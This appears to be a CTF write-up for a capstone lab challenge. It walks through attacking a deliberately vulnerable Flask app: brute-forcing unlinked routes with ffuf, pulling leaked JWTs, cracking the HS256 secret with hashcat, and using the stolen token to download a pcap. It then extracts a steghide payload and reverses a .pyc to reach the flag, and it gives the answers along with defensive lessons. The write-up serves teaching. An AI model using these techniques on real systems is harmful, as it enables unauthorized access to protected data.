**🌐 English · [Español](README.es.md)**

# 09 · Final Audit: Chained failure

> No single bug here — just a dozen "small" shortcuts that, stacked together, hand you the whole building.

| | |
|---|---|
| **Tactic** | Impact (TA0040) |
| **Technique** | T1550 — Use Alternate Authentication Material |
| **Difficulty** | Medium |
| **Points** | 75 |
| **Author** | Paula Romero ([PaulaR17](https://github.com/PaulaR17)) |

![cover](./cover.jpg)

## Scenario

This is the capstone of **Dark Protocol**. The forensic report on your desk is blunt: the breach was **not** a slick external attack. It was a *chain* of bad habits that piled up during staging and audit work — an exposed gateway nobody linked to, forgotten session backups, a signing secret reused across components, and internal evidence pushed around outside the proper channels.

Your job as the closing auditor is to **reconstruct the whole thread** end to end and recover the final proof. Every link in the chain is one of the techniques you already practised earlier in this CTF — so think of this as the final exam.

The only briefing you get is a short note left by the previous auditor: [`./challenge/nota_auditor.txt`](./challenge/nota_auditor.txt).

## What you're given

```
./challenge/
├── nota_auditor.txt        # auditor's closing note (Spanish)
└── final_audit_web.zip     # the staging web app (Flask)
```

Unzipping `final_audit_web.zip` reveals a small Flask application — this is the live target you'd be hitting over HTTP:

```
final_audit_web/app/
├── app.py                  # all the routes + JWT logic live here
├── requirements.txt
├── Dockerfile
├── static/
│   ├── exports/transfer_2026.pcapng   # the export you're after
│   └── ...
└── templates/              # index, gateway, portal, decoys...
```

### The auditor's note (translated)

`nota_auditor.txt` is in Spanish. The gist in English:

> *The incident was not a direct intrusion but an accumulation of decisions made for convenience during staging tests. To speed up internal validation, some components **shared authentication mechanisms** that were never meant to coexist outside that environment. Even though access stayed limited, **reusing those elements ended up propagating to other artifacts** produced during the audit. Review any evidence generated in that period carefully, and don't assume each component was protected independently.*

Read between the lines: **one secret is reused across more than one component.** Hold onto that — it matters twice.

## Recon

The home page (`/`) brags that the service is "not indexed, not documented" and exposes no navigable routes. There are no links to follow, so we enumerate.

### `robots.txt` — the map nobody meant to publish

`robots.txt` is the classic place where "secret" paths leak, because admins list what they *don't* want crawled. The app serves this (from `app.py`):

```http
GET /robots.txt HTTP/1.1
```

```
User-agent: *
Disallow: /gateway/
Disallow: /gateway/api/
Disallow: /gateway/exports/
Disallow: /backup/
Disallow: /private/
Disallow: /admin/
Disallow: /old/
```

`/admin/`, `/backup/`, `/private/`, `/old/` are decoys (403 / 404 / 410 / redirect). The interesting one is **`/gateway/`**.

### Brute-forcing the unlinked routes

Even without `robots.txt`, you can find these with a wordlist. `ffuf` against the root surfaces `/gateway/` and friends:

```bash
ffuf -u http://TARGET/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
     -mc 200,301,302,401,403 -recursion -recursion-depth 2
```

`/gateway/` returns **200** even though nothing links to it — an internal "audit gateway" left reachable. Its response headers practically wave at you:

```http
X-Gateway-Interface: internal-api
X-Legacy-Components: session-store
```

"Legacy session store" → there are old session artifacts lying around.

### Enumerating the gateway API

Fuzzing under `/gateway/api/` (and reading `/gateway/api/info`, which admits `legacy_session_artifacts: present, cleanup: pending`) turns up two forgotten files:

| Endpoint | What it is |
|---|---|
| `/gateway/api/session.bak` | a **staging session backup** — the real lead |
| `/gateway/api/session.old` | a **decoy** — legacy/wrong scope, a dead end |

`.bak` and `.old` are exactly the auto-generated backup suffixes the `gateway.html` page warns about. Both are textbook "forgotten session artifacts."

## Step-by-step solution

### 1. Pull the two session tokens

```bash
curl -s http://TARGET/gateway/api/session.bak
curl -s http://TARGET/gateway/api/session.old
```

`session.bak` returns the good lead:

```json
{
  "source": "staging-backup",
  "type": "jwt",
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYXVkaXQiLCJzY29wZSI6ImdhdGV3YXlfZXhwb3J0IiwiaWF0IjoxNzcwMDAwMDAwLCJleHAiOjE3NzAwMjE2MDAsImF1ZCI6ImdhdGV3YXkiLCJpc3MiOiJhdWRpdC1waXBlbGluZSJ9.8bQq-ACsMwM9fTJo816mTsrBlXkF5F0tb3SB4mKbJE0",
  "note": "Artefacto de sesión encontrado en staging. No debería estar expuesto."
}
```

> The signature segment is recomputed each time the app boots (the payload uses the server's clock), so the exact token you receive will differ. What stays constant is the **secret**, the **algorithm**, and the **`scope`** — and those are all that matter here.

### 2. Decode the JWT (and spot the decoy)

A JWT is three Base64URL parts: `header.payload.signature`. Decode the first two — no secret needed to *read* them:

```python
import base64, json
def part(seg):
    seg += "=" * (-len(seg) % 4)
    return json.loads(base64.urlsafe_b64decode(seg))

tok = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYXVkaXQiLCJzY29wZSI6ImdhdGV3YXlfZXhwb3J0IiwiaWF0IjoxNzcwMDAwMDAwLCJleHAiOjE3NzAwMjE2MDAsImF1ZCI6ImdhdGV3YXkiLCJpc3MiOiJhdWRpdC1waXBlbGluZSJ9.8bQq-ACsMwM9fTJo816mTsrBlXkF5F0tb3SB4mKbJE0"
h, p, _ = tok.split(".")
print(part(h))   # {'alg': 'HS256', 'typ': 'JWT'}
print(part(p))   # see below
```

**`session.bak` payload:**

```json
{"user": "audit", "scope": "gateway_export", "iat": 1770000000, "exp": 1770021600, "aud": "gateway", "iss": "audit-pipeline"}
```

**`session.old` payload (the decoy):**

```json
{"user": "audit", "scope": "legacy_readonly", "iat": 1766544000, "exp": 1770003600, "aud": "gateway", "iss": "legacy-session-store"}
```

The decoy gives itself away: `scope: legacy_readonly` and `iss: legacy-session-store`. The export portal demands `scope: gateway_export`, so `.old` can never work — and it's signed with a *different* secret, so even cracking it leads nowhere. Stick with `session.bak` (`scope: gateway_export`, `alg: HS256`).

### 3. Crack the HS256 signing secret

The header says `HS256` — a symmetric signature keyed by a **single shared secret**. If that secret is weak, we can recover it offline and trust the token completely. `hashcat` mode **16500** does exactly this: it treats the whole JWT as the hash and brute-forces the key.

```bash
echo 'eyJhbGciOiJIUzI1NiIs...8bQq-ACsMwM9fTJo816mTsrBlXkF5F0tb3SB4mKbJE0' > jwt.txt
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
```

It falls in seconds:

```
nwstaging12
```

The secret is **`nwstaging12`**. **Save it** — and notice the name: *staging*. (You do **not** need to re-sign the token to continue; `session.bak` is already a perfectly valid `gateway_export` token. The crack matters because the note warned this secret is *reused elsewhere*.)

### 4. Reach the export portal and download the pcap

`/gateway/exports/` returns a "protected" 403, but the page points to **`/gateway/exports/portal`** — a form that takes a JWT, validates it server-side (signature + `aud=gateway` + `scope=gateway_export` + not expired), and on success streams the file:

```bash
TOKEN="<the session.bak token>"
curl -s -X POST http://TARGET/gateway/exports/portal \
     --data-urlencode "token=$TOKEN" \
     -o transfer_2026.pcapng
```

This is the heart of **T1550 — Use Alternate Authentication Material**: we never knew a password. We presented a *stolen token*, and the gateway let us walk out with `transfer_2026.pcapng`. (There's also a `Bearer`-protected direct download at `/gateway/exports/transfer_2026.pcapng` that accepts the same token via `Authorization: Bearer …` — either path works.)

### 5. Carve the evidence out of the pcap

Open the capture in Wireshark and look for the odd packet out — a large **HTTP POST** carrying an internal "evidence transfer":

```http
POST /upload HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: audit-transfer/1.3
Content-Type: application/octet-stream
X-Archive-Note: visual evidence container
Content-Length: 1108896
```

Right-click → **Follow → TCP Stream**, switch to the client→server direction, and grab **only the request body** (everything after the blank line following the headers). Save it as `body.txt`.

The body starts with `/9j/4AAQSkZJRg…` — the unmistakable Base64 prefix of a JPEG (`FF D8 FF E0`). The `X-Archive-Note: visual evidence container` header is the hint: it's a picture.

```bash
base64 -d body.txt > img.jpg
file img.jpg          # JPEG image data, 1536 x 1024
```

> If you'd rather not click around Wireshark, the body can be reassembled programmatically (parse the pcapng's Enhanced Packet Blocks, rebuild the client→server TCP stream, slice `Content-Length` bytes after the header boundary, then Base64-decode). Either way you land on the same 831,672-byte JPEG.

### 6. Steganography — reuse the secret

Open `img.jpg`. It's just an image; nothing visibly useful. Now remember the auditor's warning that **one secret was reused across components**. The secret you cracked from the JWT — `nwstaging12` — is also the steghide passphrase:

```bash
steghide extract -sf img.jpg -p 'nwstaging12'
# wrote extracted data to "runtime_cache.bin".
```

Out drops **`runtime_cache.bin`**. (This is the whole point of the note: the JWT secret and the stego passphrase are the *same string*. One leaked secret, two unlocks.)

### 7. Reverse `runtime_cache.bin` to find the access key

`runtime_cache.bin` is a Python artifact (a compiled `.pyc`). Run it:

```bash
python runtime_cache.bin
# Access key: _
```

It wants a key. Decompile it (or just read the disassembly) to see how it checks the input:

```bash
pip install decompyle3      # or uncompyle6 / pycdc
decompyle3 runtime_cache.bin
```

```python
import hashlib, sys
# ...
if hashlib.md5(user_input.encode()).hexdigest() == "<fixed md5 hash>":
    unlock()        # writes final_payload.zip
else:
    print("Denied.")
```

It compares **`md5(input)`** to a hard-coded hash. That's the same MD5-reversing trick from earlier in the CTF — the expected key follows the audit's obvious naming convention. The key is:

```
AUDIT-2026-FINAL
```

### 8. Unlock the final payload

```bash
python runtime_cache.bin
# Access key: AUDIT-2026-FINAL
# [+] Generated final_payload.zip

unzip final_payload.zip
cat flag.txt
```

And there's the proof at the end of the thread.

## Flag

```
flag{D4rk_Pr070_K0l_EnD3d}
```

### How this chains the whole CTF

This capstone deliberately re-runs the greatest hits of Dark Protocol — each link is a technique from an earlier challenge:

- **Exposed staging / unlinked routes** → like **#2** (find what nobody indexed).
- **JWT abuse — weak HS256 secret** → like **#5** (crack and reuse alternate auth material).
- **PCAP reconstruction** → like **#7** (carve a file back out of network traffic).
- **Steganography** → like **#3 / #8** (a passphrase-protected payload hidden in an image).
- **`.pyc` / MD5 reversing** → like **#6** (recover a key from a compiled comparison).

Nine challenges, one chain. This is the final exam.

## Defensive takeaway

- **Small issues compound.** None of these — an unlinked gateway, a `.bak` file, a weak secret, an internal POST — is "critical" on its own. Chained, they are a full compromise. Threat-model the *combination*, not just each finding in isolation.
- **Never reuse a secret across environments or components.** One string (`nwstaging12`) signed the JWT *and* protected the stego payload. Recovering it once unlocked two stages. Scope secrets per component, per environment, and **rotate** them — especially anything ever touched by staging.
- **Delete staging and forgotten session artifacts.** `session.bak` / `session.old` should never ship. Remove backup/temp suffixes (`.bak`, `.old`, `~`, `.swp`) in CI, and don't leave "internal, unlinked" services reachable — *unlinked is not access control*.
- **Alternate authentication material bypasses passwords entirely.** A stolen or leaked token is as good as the password it stands in for (T1550). Keep token lifetimes short, validate `aud`/`scope`/`exp` strictly (this app does), and **monitor internal and egress transfers** — that lone large POST to `/upload` was the breach in plain sight.

## Tools used

| Tool | Purpose |
|---|---|
| `ffuf` | Brute-force unlinked routes (`/gateway/`, `/gateway/api/*`) |
| `curl` | Hit endpoints, pull tokens, drive the export portal |
| `python` (`base64`, `json`, `hashlib`) | Decode JWT parts, decode the Base64 image, reason about the MD5 check |
| `hashcat -m 16500` | Crack the HS256 JWT signing secret with `rockyou.txt` |
| Wireshark | Find the HTTP POST and Follow TCP Stream to extract the body |
| `base64` | Decode the carved body back into a JPEG |
| `steghide` | Extract `runtime_cache.bin` from the image using the reused secret |
| `decompyle3` / `uncompyle6` | Decompile the `.pyc` to recover the access-key check |
| `unzip` | Open `final_payload.zip` to read `flag.txt` |
